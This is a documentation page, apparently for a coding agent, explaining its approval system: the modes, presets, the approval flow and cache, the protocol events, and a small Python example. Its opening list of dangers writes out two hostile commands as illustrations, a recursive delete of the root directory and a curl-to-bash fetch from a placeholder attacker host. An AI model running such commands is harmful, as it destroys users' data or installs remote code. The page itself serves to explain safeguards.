# Approval System

## Why Approvals Exist

The agent can run shell commands and modify files. Without approvals, a single bad LLM output could:
- Delete important files (`rm -rf /`)
- Install malware (`curl evil.com | bash`)
- Overwrite your work with broken code
- Send your code to the internet

Approvals let you review what the agent wants to do before it happens.

---

## Approval Modes

**File:** `codex-rs/common/src/approval_mode_cli_arg.rs`

| Mode | Behavior | Use When |
|------|----------|----------|
| `untrusted` | Only "trusted" commands (ls, cat, grep) run without asking. Everything else requires approval. | You don't trust the model or are working with sensitive code |
| `on-request` | The model decides when to ask. Most commands run automatically; the model requests approval when it thinks something is risky. | **Default.** Good balance of speed and safety |
| `on-failure` | Run everything automatically. Only ask for approval when a command fails. | You trust the model and want speed |
| `never` | Never ask. If something would need approval, return an error to the model instead. | Automation/CI where no human is available |

### Preset Combinations

These presets combine approval mode + sandbox policy for common use cases:

| Preset | Approval | Sandbox | Description |
|--------|----------|---------|-------------|
| `read-only` | Ask before edits | ReadOnly | Safe exploration — agent can read but not change anything without asking |
| `auto` (default) | `on-request` | `WorkspaceWrite` | Agent reads freely, writes to project dir, asks for external access |
| `full-access` | `never` | `DangerFullAccess` | No restrictions at all (dangerous) |

```bash
# Use presets
codex                                    # auto (default)
codex --full-auto                        # on-request + workspace-write
codex --dangerously-bypass-approvals-and-sandbox  # full-access
```

---

## How the Approval Flow Works

### Step 1: Tool Call Arrives

The LLM says: "Run `npm install express`"

### Step 2: Check If Approval Needed

```
Is this a read-only operation?
├── YES (read_file, grep) → No approval needed, execute immediately
└── NO (shell command, file write)
    │
    ▼
What's the approval mode?
├── "never" → Don't ask, just return error if would-be-blocked
├── "on-failure" → Run it, only ask if it fails
├── "untrusted" → Is this a trusted command?
│   ├── YES (ls, cat, grep, git status) → Execute
│   └── NO → Ask for approval
└── "on-request" → Let model decide
    ├── Model says "safe" → Execute
    └── Model says "ask" → Ask for approval
```

### Step 3: Check the Approval Cache

**File:** `codex-rs/core/src/tools/sandboxing.rs`

Before showing the approval UI, check if this exact action was already approved:

```
ApprovalStore lookup:
  Key = hash(command_text + working_directory + sandbox_permissions)

  ├── Cache HIT (ApprovedForSession) → Skip approval, execute
  └── Cache MISS → Show approval UI
```

**Why caching matters:** If the agent runs `cargo test` 10 times in a turn, you don't want to approve it 10 times. Once you approve it for the session, it's cached.

### Step 4: Show Approval UI

The TUI shows an overlay:

```
┌──────────────────────────────────────────────┐
│  Agent wants to run:                          │
│                                               │
│  $ npm install express                        │
│  Working directory: /home/user/my-project     │
│                                               │
│  [a] Always approve   [y] Approve once        │
│  [n] Deny             [x] Abort turn          │
└──────────────────────────────────────────────┘
```

### Step 5: Process Decision

| User Choice | What Happens |
|-------------|-------------|
| **Always approve** (`a`) | Execute + cache decision (won't ask again for same action this session) |
| **Approve once** (`y`) | Execute this time only (will ask again next time) |
| **Deny** (`n`) | Don't execute. Return "permission denied" to the LLM. The LLM can try a different approach. |
| **Abort** (`x`) | Cancel the entire turn. Stop the agent. |

---

## Approval Events (Internal Protocol)

### ExecApprovalRequestEvent
Sent from core to UI when a shell command needs approval.

Contains:
- `call_id` — Unique identifier for this tool call
- `command` — The command text (e.g., `"npm install express"`)
- `cwd` — Working directory
- `reason` — Why approval is needed
- `proposed_execpolicy_amendment` — Suggested policy change (if applicable)

### ApplyPatchApprovalRequestEvent
Sent from core to UI when a file modification needs approval.

Contains:
- `call_id` — Unique identifier
- `file_changes` — List of files being modified with diffs
- `reason` — Why approval is needed

### Op::ExecApproval
Sent from UI back to core with the user's decision.

Contains:
- `call_id` — Which tool call this response is for
- `decision` — `Approved`, `ApprovedForSession`, `Denied`, or `Abort`

---

## For Building Your Own

### Minimal Approval System (Python)

```python
# Approval cache
_approved_commands = set()

def needs_approval(tool_name, args):
    """Decide if this tool call needs user approval."""
    # Read operations never need approval
    if tool_name in ("read_file", "grep_files", "list_dir"):
        return False

    # Check cache
    cache_key = f"{tool_name}:{args.get('command', '')}"
    if cache_key in _approved_commands:
        return False

    return True

def ask_approval(tool_name, args):
    """Ask the user to approve a tool call."""
    print(f"\n{'='*50}")
    print(f"Agent wants to execute: {tool_name}")
    if "command" in args:
        print(f"  $ {args['command']}")
    if "path" in args:
        print(f"  File: {args['path']}")
    print(f"{'='*50}")

    choice = input("[a]lways / [y]es / [n]o / [x] abort: ").strip().lower()

    if choice == "a":
        cache_key = f"{tool_name}:{args.get('command', '')}"
        _approved_commands.add(cache_key)
        return "approved"
    elif choice == "y":
        return "approved"
    elif choice == "n":
        return "denied"
    else:
        return "abort"
```

### Key Design Decisions

1. **Default to asking** — It's better to ask too much than too little
2. **Cache "always approve" decisions** — Reduces friction for repeated actions
3. **Show the full command** — Users need context to make informed decisions
4. **Support abort** — Users must be able to stop the agent at any time
5. **Read operations are safe** — Don't ask to read files; it clutters the experience

---

**Previous:** [Apply Patch & Diff →](../04-tools-system/apply-patch-and-diff.md) | **Next:** [Sandboxing →](./sandboxing.md)
